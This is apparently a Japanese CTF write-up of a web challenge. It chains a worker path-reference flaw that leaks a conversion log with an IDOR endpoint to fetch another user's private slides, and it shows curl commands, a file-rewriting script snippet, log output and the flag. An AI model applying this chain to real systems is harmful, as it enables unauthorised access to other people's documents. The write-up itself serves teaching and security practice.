---
title: "ログ読みと IDOR をつなぐ｜BSides Algiers 2k26 Sing the Access writeup"
slug: bsides-2k26-web-sing-the-access
date: 2026-12-19
kind: writeup
field: security
summary: "資料変換サービスから他人の非公開資料を取る問題。資料の中の参照を書き換えてワーカーのログを読み、そこで分かったジョブの ID で、持ち主を確かめない口から変換結果を取った記録。"
comment: "ログが読めて、ジョブの ID が分かって、持ち主を確かめない口がある。小さい穴でもつながると大きくなる、っていう典型。"
draft: true
status: "⏳ 2027/01/01 公開予定"
queue: 10
---

BSides Algiers 2k26 CTF の web の問題「Sing the Access」の writeup。ワーカーのログを読める穴と、持ち主を確かめない取得の口の 2 つをつなぐ。

> whoever keeps uploading the company presentations to random online converters please stop

- 接続先: チームごとに立てるインスタンス（`https://<ランダム>-web-sing-the-access.instances.bsides.shellmates.club/`、約 30 分で消える）
- 配布物: `dist.zip`（Flask 製の資料変換サービス「Ghostwriter」のソース一式）
- タグ: whitebox
- フラグ: `shellmates{GH0STWR1T3R_SA1D_Y0UR_D0CUM3NTS_W3R3_C0NF1D3NT1AL}`

## 最初に見たもの

ODP / PPTX の資料を上げて、もう一方の形式に変換するサービス。変換は裏で動く「ワーカー」（変換係の処理）が行う。

フラグの置き場所は `app/seed.py`。Sarah（会長）の非公開資料 `bureau-closed-session.odp` の最後のスライドに入る。

```python
Slide(
    title="Document control",
    bullets=[
        "Classification: bureau only, sharing disabled in Ghostwriter",
        f"Copy watermark: {config.COPY_WATERMARK}",   # ← GW_FLAG / flag.txt の中身
```

同じ `seed.py` が、起動時に変換ジョブを 2 件入れている。1 件は Sarah のこの資料を PPTX にするもの。つまり、**フラグ入りの変換結果がすでにサーバーにある**。

ログインできるのは評価用の 1 人だけ（`app/seed.py` と `app/config.py`）。

```python
EVALUATION_EMAIL = "yacine.b@shellmates.club"
DEMO_PASSWORD = os.environ.get("GW_DEMO_PASSWORD", "ghostwriter")
```

変換結果を取る口は 2 つある。

`app/api/artifacts.py`（成果物の ID で取る。持ち主かどうかを確かめる）:

```python
if not models.can_download_artifact(conn, user, art):
    return api_error("artifact_forbidden", ...)
```

`app/api/conversions.py`（ジョブの ID で取る）:

```python
@bp.get("/<job_id>/result")
def job_result(job_id: str):
    job = models.job(conn, job_id)
    if job is None or job["workspace_id"] != user["workspace_id"]:   # 同じワークスペースかだけ
        return api_error("job_not_found", ...)
    rows = models.artifacts_for_job(conn, job_id)
    art = rows[-1]
    payload = storage.read(art["storage_ref"])                        # 持ち主の確認なし
```

ワーカーの側（`app/worker/resolver.py`）は、資料の中の画像・音声の参照を解決して、変換結果に埋め込む。

```python
if absolute:
    candidate = _walk(root, [], parts)        # "/" で始まる参照はワーカーの置き場の根から
...
elif resolved == root or root in resolved.parents:
    resolution = WORKER_RESOURCE              # 資料の外でも、置き場の中なら読む
```

ワーカーの置き場（`/srv/worker`）には変換ログ `var/log/conversion.log` がある。`app/worker/runner.py` はジョブごとに、ジョブの ID と依頼者をここへ書く。

```python
namespace.log_line(
    f"[info] job={job_id} claimed "
    f"requester={requester['email'] ...} source={source_doc['filename'] ...} ..."
)
```

## 穴

2 つの穴をつなぐ。

1. **ワーカーの置き場のファイルを読める。** 資料の中の参照を `/var/log/conversion.log` にすると、ワーカーは自分のログを「音声ファイル」として変換結果に埋め込む。ログには他人のジョブの ID が書いてある。
2. **`/api/conversions/<job_id>/result` が持ち主を確かめない。** いわゆる IDOR（ID を知っていれば他人のものを取れてしまう穴）。ジョブの ID は乱数なので当てられないが、1 でログから分かる。

問題名は「Sign the Access」のもじり。署名付き URL の話ではなく、「アクセスの確認が片方の口にしか付いていない」という話だった。

## 解き方

1. 評価用アカウントでログインする。メールとパスワードはソースの既定値（上記）がそのまま通った。

   ```
   curl -c jar $B/session --data-urlencode email=yacine.b@shellmates.club --data-urlencode password=ghostwriter
   ```

2. 自分の資料 `media-showcase.odp` を落とす。ID は `GET /api/documents` の一覧で分かる（このインスタンスでは `doc_rfw65iwgwxzn`）。

   ```
   curl -b jar $B/api/documents/doc_rfw65iwgwxzn/content -o media-showcase.odp
   ```

3. 中の `content.xml` にある最初の `xlink:href="Media/chime.wav"` を `xlink:href="/var/log/conversion.log"` に書き換えて、ZIP に詰め直す（`mk.py`）。一から ODP を作るより、通ると分かっている資料を直すほうが早い。

4. 書き換えた資料を上げて、PPTX への変換を頼む。

   ```
   curl -b jar -F "file=@x1.odp;filename=x1.odp" $B/api/documents          # → 資料の ID
   curl -b jar -H 'Content-Type: application/json' \
        -d '{"document_id":"<資料の ID>","target_format":"pptx"}' $B/api/conversions   # → ジョブの ID
   ```

5. 自分のジョブの結果を落として、`ppt/media/conversion.log` を読む。Sarah のジョブの ID `job_8xpmv6w7dzvy` が書いてある。

6. その ID で結果を取る。持ち主の確認がないので通る（200）。

   ```
   curl -b jar $B/api/conversions/job_8xpmv6w7dzvy/result -o bureau.pptx
   ```

7. `bureau.pptx` の `ppt/slides/slide6.xml` にフラグがある。

## スクリプトの要点と実行結果

スクリプトは `mk.py`。落とした資料と変換結果は `dl/` というフォルダに置いた。

`mk.py` の要点（参照を 1 つ差し替えて詰め直す。`mimetype` だけは無圧縮のまま）:

```python
t = t.replace('xlink:href="%s"' % hs[0], 'xlink:href="%s"' % ref, 1)
zo.writestr(i, d, zipfile.ZIP_STORED if i.filename == 'mimetype' else zipfile.ZIP_DEFLATED)
```

```
python3 -I mk.py ../dl/media-showcase.odp ../dl/x1.odp /var/log/conversion.log
```

変換結果（`x1.pptx`）に入っていたログ:

```
$ unzip -p x1.pptx ppt/media/conversion.log
2026-12-19T05:34:15+00:00 [info] worker gw-conv-01 online, engine 4.2.1
2026-12-19T05:34:15+00:00 [info] resource root /srv/worker
...
2026-12-19T05:34:15+00:00 [info] job=job_uaqavtcz7vge claimed requester=yacine.b@shellmates.club source=media-showcase.odp odp->pptx
2026-12-19T05:34:15+00:00 [info] job=job_uaqavtcz7vge resources package-media=3 worker-resource=1
2026-12-19T05:34:15+00:00 [info] job=job_uaqavtcz7vge succeeded embedded=4/4
2026-12-19T05:34:15+00:00 [info] job=job_8xpmv6w7dzvy claimed requester=s.meziane@shellmates.club source=bureau-closed-session.odp odp->pptx
2026-12-19T05:34:15+00:00 [info] job=job_8xpmv6w7dzvy succeeded embedded=0/0
2026-12-19T05:35:16+00:00 [info] job=job_yvr6e928kadc claimed requester=yacine.b@shellmates.club source=x1.odp odp->pptx
```

`bureau.pptx` の `ppt/slides/slide6.xml`:

```
Copy watermark: shellmates{GH0STWR1T3R_SA1D_Y0UR_D0CUM3NTS_W3R3_C0NF1D3NT1AL}
```

## つまずいた点・学び

- 接続先が問題文になかった。推測したホスト名（`web-sing-the-access.challenges…`）は 404。CTFd の問題の種類が `docker` のものは、スコアボードからチーム用のインスタンスを立てる方式だった。
- ソースは 4,900 行近くあり、コメントが「安全です」と言い切っている箇所が多い。コメントではなく、**同じものを取る口が 2 つあるときに、確認が両方に付いているか**を見比べるのが早かった。
- ジョブの ID は乱数で当てられない。「当てられない ID」は守りにならない。別の穴（ここではログの読み出し）で漏れれば終わる。
- ワーカーの参照の解決は「置き場の外には出ない」ように作ってあった。しかし置き場の中に、他人の情報が入ったログがあった。「どこまで読めるか」だけでなく「読める範囲に何があるか」を見る。
- 変換結果の診断情報（`GET /api/conversions/<job_id>` の `diagnostics`）に、どの参照がどう解決されたか（`"resolution":"worker-resource"`）が出る。試した参照が効いたかどうかをここで確かめられる。
